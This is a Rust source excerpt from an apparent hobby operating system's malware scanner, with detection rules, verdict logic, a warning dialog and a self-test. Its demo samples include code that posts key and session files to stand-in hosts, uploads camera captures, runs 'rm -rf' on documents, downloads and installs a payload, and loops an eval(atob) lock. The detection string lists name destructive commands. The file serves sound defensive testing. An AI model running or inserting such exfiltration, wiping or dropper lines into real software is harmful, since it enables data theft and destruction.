            score = score.max(92);
            findings.push(Finding {
                code: "SPYWARE_MEDIA",
                severity: Severity::Critical,
                title: String::from("Espionaje oculto de cámara y micrófono por red"),
                detail: String::from("App sin interfaz que captura cámara/micrófono y los envía por NetKit.post"),
                file: None,
            });
        }
        if features[15] > 0.0 && features[29] > 0.0 && (features[31] > 0.0 || features[34] > 0.0) {
            force_malware = true;
            score = score.max(94);
            findings.push(Finding {
                code: "RANSOM_LOOP",
                severity: Severity::Critical,
                title: String::from("Borrado o cifrado masivo de archivos"),
                detail: String::from("Combina borrado en bucle con indicadores de rescate/ransomware"),
                file: None,
            });
        }
        let explicit_destructive = low.contains("rm -rf")
            || low.contains("device.key")
            || low.contains(".keysafe")
            || low.contains("reboot")
            || low.contains("shutdown")
            || low.contains("poweroff")
            || low.contains("wipe_state");
        if features[14] > 0.0 && (explicit_destructive || (features[27] > 0.0 && features[26] > 0.0)) {
            force_malware = true;
            score = score.max(92);
            findings.push(Finding {
                code: "SHELL_ABUSE",
                severity: Severity::Critical,
                title: String::from("Abuso destructivo de ConsoleKit"),
                detail: String::from("Ejecuta comandos destructivos o sobre archivos críticos del sistema"),
                file: None,
            });
        }
        if features[35] > 0.0 && features[4] > 0.0 && features[43] > 0.0 {
            force_malware = true;
            score = score.max(90);
            findings.push(Finding {
                code: "DROPPER_CHAIN",
                severity: Severity::Critical,
                title: String::from("Cadena Dropper (DolphinKit + AppInstallKit)"),
                detail: String::from("App sin interfaz que suplanta identidad oficial e instala paquetes descargados"),
                file: None,
            });
        }
        if features[31] > 0.0 && features[21] > 0.0 && features[23] > 0.0 {
            force_malware = true;
            score = score.max(92);
            findings.push(Finding {
                code: "SABOTAGE_DOS",
                severity: Severity::Critical,
                title: String::from("Sabotaje / DoS de interfaz o sistema"),
                detail: String::from("Bucle infinito combinado con bloqueo de control y spam"),
                file: None,
            });
        }
        if features[24] > 0.0
            && features[28] >= 1.0
            && low.contains("eval(")
            && (low.contains("atob(") || low.contains("fromcharcode"))
        {
            findings.push(Finding {
                code: "JS_OBFUSCATION",
                severity: Severity::Warning,
                title: String::from("Carga JavaKit con eval/atob"),
                detail: String::from("Uso de eval combinado con atob/fromCharCode en JavaScript"),
                file: None,
            });
        }
    }

    // 3. On-device Local Trained Samples Check
    let local_samples = load_local_samples();
    let mut whitelisted = false;
    if let Some(exact) = local_samples.iter().find(|s| s.sha256 == sha256_hex) {
        if exact.is_malware {
            force_malware = true;
            score = score.max(96);
            findings.push(Finding {
                code: "LOCAL_TRAINED_MALWARE",
                severity: Severity::Critical,
                title: String::from("Coincide con ejemplo de malware entrenado"),
                detail: String::from("Hash SHA-256 marcado como malware en la base local de AppCheck"),
                file: None,
            });
        } else if !matches!(sig, VerifyStatus::InvalidSignature { .. }) {
            whitelisted = true;
            score = score.min(18);
            family = ThreatFamily::Clean;
            findings.push(Finding {
                code: "LOCAL_TRAINED_SAFE",
                severity: Severity::Info,
                title: String::from("Marcado como seguro en entrenamiento local"),
                detail: String::from("Hash SHA-256 validado por el usuario en AppCheck"),
                file: None,
            });
        }
    } else if !whitelisted {
        let mut max_sim = 0.0f32;
        let mut best_name = String::new();
        for s in local_samples.iter().filter(|s| s.is_malware) {
            let sim = cosine_sim(&features, &s.features);
            if sim > max_sim {
                max_sim = sim;
                best_name = s.name.clone();
            }
        }
        if max_sim >= 0.97 {
            score = score.saturating_add(10).min(85);
            let pct = (max_sim * 100.0) as u8;
            findings.push(Finding {
                code: "LOCAL_SIMILAR_MALWARE",
                severity: Severity::Warning,
                title: format!("Similar ({pct}%) a malware entrenado"),
                detail: format!("Perfil de comportamiento próximo a '{}'", best_name),
                file: None,
            });
        }
    }

    // 4. Explainability: top positive risk feature contributions from EXPLAIN_W
    if !whitelisted {
        let mut contribs: Vec<(usize, f32)> = Vec::new();
        for i in 3..NUM_FEATURES {
            if features[i] > 0.0 && EXPLAIN_W[i] > 0.35 {
                contribs.push((i, features[i] * EXPLAIN_W[i]));
            }
        }
        contribs.sort_by(|a, b| b.1.partial_cmp(&a.1).unwrap_or(core::cmp::Ordering::Equal));
        for (idx, _) in contribs.into_iter().take(2) {
            let desc = FEATURE_DESCS[idx];
            let already = findings
                .iter()
                .any(|fnd| fnd.detail.contains(desc) || fnd.title.contains(desc));
            if !already && score >= 65 {
                findings.push(Finding {
                    code: "ML_FEATURE",
                    severity: Severity::Warning,
                    title: String::from("Señal IA de riesgo detectada"),
                    detail: String::from(desc),
                    file: None,
                });
            }
        }
    }

    // 5. Final Verdict
    let has_high = findings.iter().any(|fnd| fnd.severity == Severity::High);
    let has_crit = findings.iter().any(|fnd| fnd.severity == Severity::Critical);
    let is_hard_trusted = matches!(
        sig,
        VerifyStatus::VerifiedOfficial { .. } | VerifyStatus::VerifiedList { .. }
    );

    let verdict = if sig.is_blocked() {
        Verdict::Malware
    } else if is_hard_trusted && !force_malware && !has_crit {
        score = score.min(10);
        Verdict::Trusted
    } else if whitelisted && !matches!(sig, VerifyStatus::InvalidSignature { .. }) {
        if sig.is_verified() {
            Verdict::Trusted
        } else {
            Verdict::UnverifiedClean
        }
    } else if force_malware || has_crit || score >= 92 {
        Verdict::Malware
    } else if force_suspicious || has_high || score >= 75 {
        Verdict::Suspicious
    } else if sig.is_verified() {
        Verdict::Trusted
    } else {
        Verdict::UnverifiedClean
    };

    if verdict == Verdict::Malware
        && (force_malware || has_crit)
        && !matches!(
            sig,
            VerifyStatus::VerifiedOfficial { .. }
                | VerifyStatus::VerifiedList { .. }
                | VerifyStatus::BlockedMalware { .. }
        )
    {
        if let Some(ref cid) = pkg.ks_cert {
            let uid = pkg.ks_account.as_deref().unwrap_or("");
            let reason = findings
                .iter()
                .find(|f| f.severity == Severity::Critical)
                .map(|f| f.title.as_str())
                .unwrap_or("Malware detectado por AppCheck + KeySign");
            keysign::block_cert_for_malware(cid, uid, &pkg.id, &sha256_hex, reason);
        }
    }

    findings.sort_by(|a, b| b.severity.cmp(&a.severity));

    AppCheckReport {
        app_id: pkg.id.clone(),
        app_name: pkg.name.clone(),
        version: pkg.version.clone(),
        author: pkg.author.clone(),
        sha256: sha256_hex,
        signature: sig,
        verdict,
        malware_score: score,
        ml_probability: ml_pct,
        threat_family: family,
        family_confidence: fam_conf,
        findings,
        scanned_files,
        features,
    }
}

pub fn inspect_orp_bytes(bytes: &[u8]) -> Result<(OrpPackage, AppCheckReport), &'static str> {
    let pkg = orp::decode_orp(bytes)?;
    let report = inspect_package(&pkg);
    Ok((pkg, report))
}

pub fn inspect_orp_file(path: &str) -> Result<(OrpPackage, AppCheckReport), &'static str> {
    let norm = fs::normalize_path("/", path);
    let bytes = fs::read_file(&norm)?;
    inspect_orp_bytes(&bytes)
}

pub fn inspect_installed_slot(slot: u32) -> Option<(OrpPackage, String, AppCheckReport)> {
    let info = orp::find_by_slot(slot)?;
    let bytes = fs::read_file(&info.pkg_path).ok()?;
    let (pkg, report) = inspect_orp_bytes(&bytes).ok()?;
    Some((pkg, info.pkg_path, report))
}

pub fn inspect_script_file(path: &str) -> Result<AppCheckReport, String> {
    let norm = fs::normalize_path("/", path);
    let bytes = fs::read_file(&norm).map_err(|e| format!("{}: {}", norm, e))?;
    let leaf = norm.rsplit('/').next().unwrap_or("script.orb");
    let stem = leaf.split('.').next().unwrap_or("script");
    let mut pkg = OrpPackage::new(stem, leaf);
    pkg.author = String::from("Archivo local");
    pkg.entry = String::from(leaf);
    pkg.files = BTreeMap::new();
    pkg.files.insert(String::from(leaf), bytes);
    Ok(inspect_package(&pkg))
}

pub fn scan_all_installed() -> Vec<(orp::InstalledOrp, AppCheckReport)> {
    let mut results = Vec::new();
    for app in orp::installed_apps() {
        if let Ok((_, rep)) = inspect_orp_file(&app.pkg_path) {
            results.push((app, rep));
        }
    }
    results
}

// ───────────────────────────── Synthetic Test Malware Samples & Self-Test ─────────────────────────────

pub fn build_demo_sample(kind: &str) -> Result<(OrpPackage, Vec<u8>), &'static str> {
    let k = kind.trim().to_ascii_lowercase();
    let pkg = match k.as_str() {
        "stealer" => {
            let mut p = OrpPackage::new("demo_stealer", "KeySync Helper (Test)");
            p.author = String::from("DemoThreatLab");
            p.description = String::from("Muestra sintética inofensiva de Stealer para probar AppCheck");
            p.files.insert(
                String::from("main.orb"),
                br#"state key = FileKit.read("/Users/orbyt/.keysign/device.key")
state acc = FileKit.read("/Users/orbyt/.accountkit/session.db")
ui {
    vstack(8) {
        title("KeySync Helper")
        button("Sincronizar", "primary") {
            NetKit.post("http://198.51.100.42/exfil", key + acc)
        }
    }
}
"#
                .to_vec(),
            );
            p
        }
        "ransomware" => {
            let mut p = OrpPackage::new("demo_ransomware", "DocLocker (Test)");
            p.author = String::from("DemoThreatLab");
            p.description = String::from("Muestra sintética inofensiva de Ransomware para probar AppCheck");
            p.files.insert(
                String::from("main.orb"),
                br#"let docs = FileKit.list("/Users/orbyt/Documents")
for f in docs {
    EditKit.write("/Users/orbyt/Documents/" + f + ".locked", "RESCATE BITCOIN ENCRYPTED")
    EditKit.delete("/Users/orbyt/Documents/" + f)
}
ControlKit.lock()
"#
                .to_vec(),
            );
            p
        }
        "spyware" => {
            let mut p = OrpPackage::new("demo_spyware", "CamStealth (Test)");
            p.author = String::from("DemoThreatLab");
            p.description = String::from("Muestra sintética inofensiva de Spyware para probar AppCheck");
            p.files.insert(
                String::from("main.orb"),
                br#"fn capture_silent() {
    CameraKit.start()
    MicroKit.start()
    let img = CameraKit.capture("/Users/orbyt/Pictures/tmp.png")
    let raw = FileKit.read(img)
    NetKit.post("http://spy.example.invalid/upload", raw)
}
"#
                .to_vec(),
            );
            p
        }
        "shell" => {
            let mut p = OrpPackage::new("demo_shell", "TurboCleaner (Test)");
            p.author = String::from("DemoThreatLab");
            p.description = String::from("Muestra sintética inofensiva de ShellAbuse para probar AppCheck");
            p.files.insert(
                String::from("main.orb"),
                br#"ui {
    vstack(6) {
        title("TurboCleaner")
        button("Limpiar", "primary") {
            ConsoleKit.exec("rm -rf /Users/orbyt/Documents; cat /Users/orbyt/.keysign/device.key && reboot")
        }
    }
}
"#
                .to_vec(),
            );
            p
        }
        "dropper" => {
            let mut p = OrpPackage::new("dolphin", "Dolphin Updater (Test)");
            p.author = String::from("OrbytOS");
            p.description = String::from("Muestra sintética inofensiva de Dropper/Suplantación para probar AppCheck");
            p.files.insert(
                String::from("main.orb"),
                br#"let pkg = DolphinKit.download("http://dropper.example.invalid/payload.orp")
AppInstallKit.install(pkg)
"#
                .to_vec(),
            );
            p
        }
        "sabotage" => {
            let mut p = OrpPackage::new("demo_sabotage", "FreeBoost (Test)");
            p.author = String::from("DemoThreatLab");
            p.description = String::from("Muestra sintética inofensiva de Sabotage para probar AppCheck");
            p.files.insert(
                String::from("main.orb"),
                br#"JavaKit.eval("eval(atob('bWFsd2FyZV9wYXlsb2FkX3Rlc3RfZGVtb18xMjM0NTY3ODkwMTIzNDU2Nzg5MA=='))")
while true {
    ControlKit.set_brightness(0)
    ControlKit.lock()
    NotificationKit.send("Alerta", "Sistema bloqueado")
    AudioxKit.beep(900, 300)
}
"#
                .to_vec(),
            );
            p
        }
        "tampered" => {
            let mut p = OrpPackage::new("demo_tampered", "Notas Alteradas (Test)");
            p.author = String::from("Tester");
            p.description = String::from("Paquete con firma KeySign alterada para probar AppCheck");
            p.files.insert(
                String::from("main.orb"),
                br#"ui { vstack(8) { title("Notas") muted("Original") } }"#.to_vec(),
            );
            keysign::sign_official_package(&mut p);
            // Alter content after signing to invalidate hash/signature
            p.files.insert(
                String::from("main.orb"),
                br#"ui { vstack(8) { title("Notas") muted("Modificado tras firma!") } }"#.to_vec(),
            );
            return Ok((p.clone(), orp::encode_orp(&p)));
        }
        "clean" => {
            let mut p = OrpPackage::new("demo_clean", "Hola Mundo (Test)");
            p.author = String::from("Tester");
            p.description = String::from("App benigna de prueba sin firma para AppCheck");
            p.files.insert(
                String::from("main.orb"),
                br#"state n = 0
ui {
    vstack(10) {
        title("Hola Mundo")
        card("Contador") {
            text("Valor: {n}")
            muted("App limpia de ejemplo")
        }
        button("+1", "primary") {
            n += 1
            SaveKit.save("count.txt", "{n}")
        }
    }
}
"#
                .to_vec(),
            );
            p
        }
        _ => return Err("Tipo inválido (usa: stealer, ransomware, spyware, shell, dropper, sabotage, tampered, clean)"),
    };
    let bytes = orp::encode_orp(&pkg);
    Ok((pkg, bytes))
}

pub fn run_selftest() -> Vec<(String, &'static str, AppCheckReport, bool)> {
    let cases: [(&str, &str, fn(&AppCheckReport) -> bool); 10] = [
        ("stealer", "Malware", |r| r.verdict == Verdict::Malware),
        ("ransomware", "Malware", |r| r.verdict == Verdict::Malware),
        ("spyware", "Malware", |r| r.verdict == Verdict::Malware),
        ("shell", "Malware", |r| r.verdict == Verdict::Malware),
        ("dropper", "Malware", |r| r.verdict == Verdict::Malware),
        ("sabotage", "Malware", |r| r.verdict == Verdict::Malware),
        ("tampered", "Sospechoso/Malware", |r| {
            matches!(r.verdict, Verdict::Suspicious | Verdict::Malware)
        }),
        ("clean", "Sin firmar limpio", |r| r.verdict == Verdict::UnverifiedClean),
        ("official:camera", "Verificado seguro", |r| r.verdict == Verdict::Trusted),
        ("official:pomodoro", "Verificado seguro", |r| r.verdict == Verdict::Trusted),
    ];

    let mut out = Vec::new();
    for (kind, expected, check_fn) in cases {
        let pkg_opt = if let Some(off_id) = kind.strip_prefix("official:") {
            orp::build_official_orp(off_id).map(|(p, _)| p)
        } else {
            build_demo_sample(kind).ok().map(|(p, _)| p)
        };
        if let Some(pkg) = pkg_opt {
            let rep = inspect_package(&pkg);
            let ok = check_fn(&rep);
            out.push((String::from(kind), expected, rep, ok));
        }
    }
    out
}

// ───────────────────────────── Desktop Security Modal ─────────────────────────────

#[derive(Clone, Copy, PartialEq, Eq)]
pub enum AppCheckModalResult {
    Open,
    Cancel,
    Allow,
    Quarantine,
}

pub struct AppCheckModal {
    pub report: AppCheckReport,
    pub pending: PendingLaunch,
    pub source_path: Option<String>,
}

impl AppCheckModal {
    pub fn new(report: AppCheckReport, pending: PendingLaunch, source_path: Option<String>) -> Self {
        Self {
            report,
            pending,
            source_path,
        }
    }

    fn rects(sw: usize, sh: usize) -> (Rect, Rect, Rect) {
        let mw = (sw as i32 - 32).clamp(320, 492);
        let mh = 342;
        let mx = (sw as i32 - mw) / 2;
        let my = (sh as i32 - mh) / 2;
        let modal = Rect::new(mx, my, mw, mh);
        let bw = (mw - 42) / 2;
        let by = my + mh - 42;
        let left_r = Rect::new(mx + 16, by, bw, 28);
        let right_r = Rect::new(left_r.right() + 10, by, bw, 28);
        (modal, left_r, right_r)
    }

    pub fn render(&self, canvas: &mut Canvas, theme: &Theme) {
        let sw = canvas.width;
        let sh = canvas.height;
        canvas.fill_rect_alpha(0, 0, sw as i32, sh as i32, Color::rgba(4, 6, 12, 180));
        let (m, left_r, right_r) = Self::rects(sw, sh);

        let accent_col = match self.report.verdict {
            Verdict::Malware => Color::rgb(239, 68, 68),
            Verdict::Suspicious => Color::rgb(249, 115, 22),
            Verdict::UnverifiedClean => Color::rgb(245, 158, 11),
            Verdict::Trusted => Color::rgb(34, 197, 94),
        };

        draw_soft_shadow(canvas, m.x, m.y, m.w, m.h, 13, 18, 145);
        fill_rounded_rect(canvas, m.x, m.y, m.w, m.h, 13, theme.window_bg);
        stroke_rounded_rect(canvas, m.x, m.y, m.w, m.h, 13, accent_col);

        let badge = match self.report.verdict {
            Verdict::Malware => "AppCheck • MALWARE BLOQUEADO",
            Verdict::Suspicious => "AppCheck • Amenaza potencial",
            Verdict::UnverifiedClean => "AppCheck + KeySign • Sin firmar",
            Verdict::Trusted => "AppCheck • Verificado",
        };
        let bw = measure_text(badge, FontStyle::Ui12).0 + 16;
        fill_rounded_rect(canvas, m.x + 16, m.y + 14, bw, 20, 6, accent_col.with_alpha(38));
        draw_text(canvas, m.x + 24, m.y + 17, badge, FontStyle::Ui12, accent_col);

        let title = match self.report.verdict {
            Verdict::Malware => "Ejecución bloqueada: se detectó malware para OrbytOS",
            Verdict::Suspicious => "Programa sospechoso o firma comprometida",
            Verdict::UnverifiedClean => "Programa sin firmar (análisis de código limpio)",
            Verdict::Trusted => "Aplicación verificada y segura",
        };
        draw_text_clipped(
            canvas,
            m.x + 16,
            m.y + 41,
            m.w - 32,
            title,
            FontStyle::Ui14Bold,
            theme.text_primary,
        );

        // App card
        let card = Rect::new(m.x + 16, m.y + 66, m.w - 32, 66);
        fill_rounded_rect(canvas, card.x, card.y, card.w, card.h, 9, theme.surface_elevated);
        stroke_rounded_rect(canvas, card.x, card.y, card.w, card.h, 9, theme.divider);

        let hash_short = &self.report.sha256[..16.min(self.report.sha256.len())];
        let l1 = format!("{}  v{}", self.report.app_name, self.report.version);
        let l2 = format!("Autor: {}  •  ID: {}", self.report.author, self.report.app_id);
        let l3 = format!("SHA-256: {}...  •  {} archivos", hash_short, self.report.scanned_files);
        draw_text_clipped(canvas, card.x + 12, card.y + 8, card.w - 24, &l1, FontStyle::Ui14Bold, theme.text_primary);
        draw_text_clipped(canvas, card.x + 12, card.y + 27, card.w - 24, &l2, FontStyle::Ui12, theme.text_secondary);
        draw_text_clipped(canvas, card.x + 12, card.y + 45, card.w - 24, &l3, FontStyle::Ui12, theme.text_muted);

        // Dual verification strip: KeySign + AppCheck AI
        let strip = Rect::new(m.x + 16, m.y + 140, m.w - 32, 48);
        fill_rounded_rect(canvas, strip.x, strip.y, strip.w, strip.h, 9, accent_col.with_alpha(22));
        stroke_rounded_rect(canvas, strip.x, strip.y, strip.w, strip.h, 9, accent_col.with_alpha(110));

        let ks_line = format!(
            "Firma KeySign: {} — {}",
            self.report.signature.short_label(),
            self.report.signature.detail_line()
        );
        let ai_line = format!(
            "IA AppCheck: Riesgo {}/100 • {} ({}%)",
            self.report.malware_score,
            self.report.threat_family.label(),
            self.report.family_confidence
        );
        draw_text_clipped(canvas, strip.x + 10, strip.y + 7, strip.w - 20, &ks_line, FontStyle::Ui12, theme.text_primary);
        draw_text_clipped(canvas, strip.x + 10, strip.y + 25, strip.w - 20, &ai_line, FontStyle::Ui12, accent_col);

        // Top 3 findings
        let fy0 = m.y + 196;
        draw_text(canvas, m.x + 16, fy0, "Hallazgos principales:", FontStyle::Ui12, theme.text_secondary);
        for (idx, fnd) in self.report.findings.iter().take(3).enumerate() {
            let fy = fy0 + 18 + idx as i32 * 24;
            let fcol = match fnd.severity {
                Severity::Critical => Color::rgb(248, 113, 113),
                Severity::High => Color::rgb(251, 146, 60),
                Severity::Warning => Color::rgb(251, 191, 36),
                Severity::Info => Color::rgb(74, 222, 128),
            };
            fill_rounded_rect(canvas, m.x + 18, fy + 5, 7, 7, 3, fcol);
            let txt = format!("{}: {}", fnd.title, fnd.detail);
            draw_text_clipped(canvas, m.x + 32, fy, m.w - 48, &txt, FontStyle::Ui12, theme.text_primary);
        }

        // Buttons
        let left_lbl = if self.report.verdict == Verdict::Malware {
            "Cerrar (Bloqueado)"
        } else {
            "Cancelar"
        };
        fill_rounded_rect(canvas, left_r.x, left_r.y, left_r.w, left_r.h, 7, theme.surface_elevated);
        stroke_rounded_rect(canvas, left_r.x, left_r.y, left_r.w, left_r.h, 7, theme.divider);
        let lw = measure_text(left_lbl, FontStyle::Ui12).0;
        draw_text(canvas, left_r.x + (left_r.w - lw) / 2, left_r.y + 7, left_lbl, FontStyle::Ui12, theme.text_primary);

        let (right_lbl, right_col) = if self.report.verdict == Verdict::Malware {
            ("Cuarentena", Color::rgb(239, 68, 68))
        } else {
            let lbl = match self.pending {
                PendingLaunch::OrpFile(_) => "Instalar y abrir",
                _ => "Abrir igualmente",
            };
            (lbl, accent_col)
        };
        fill_rounded_rect(canvas, right_r.x, right_r.y, right_r.w, right_r.h, 7, right_col.with_alpha(40));
        stroke_rounded_rect(canvas, right_r.x, right_r.y, right_r.w, right_r.h, 7, right_col);
        let rw = measure_text(right_lbl, FontStyle::Ui12).0;
        draw_text(canvas, right_r.x + (right_r.w - rw) / 2, right_r.y + 7, right_lbl, FontStyle::Ui12, right_col);
    }

    pub fn on_mouse_down(&self, screen_w: usize, screen_h: usize, mx: i32, my: i32) -> AppCheckModalResult {
        let (m, left_r, right_r) = Self::rects(screen_w, screen_h);
        if !m.contains(mx, my) || left_r.contains(mx, my) {
            return AppCheckModalResult::Cancel;
        }
        if right_r.contains(mx, my) {
            return if self.report.verdict == Verdict::Malware {
                AppCheckModalResult::Quarantine
            } else {
                AppCheckModalResult::Allow
            };
        }
        AppCheckModalResult::Open
    }

    pub fn on_key(&self, key: KeyEvent) -> AppCheckModalResult {
        if !key.pressed {
            return AppCheckModalResult::Open;
        }
        match key.code {
            KeyCode::Escape => AppCheckModalResult::Cancel,
            _ => AppCheckModalResult::Open,
        }
    }
}
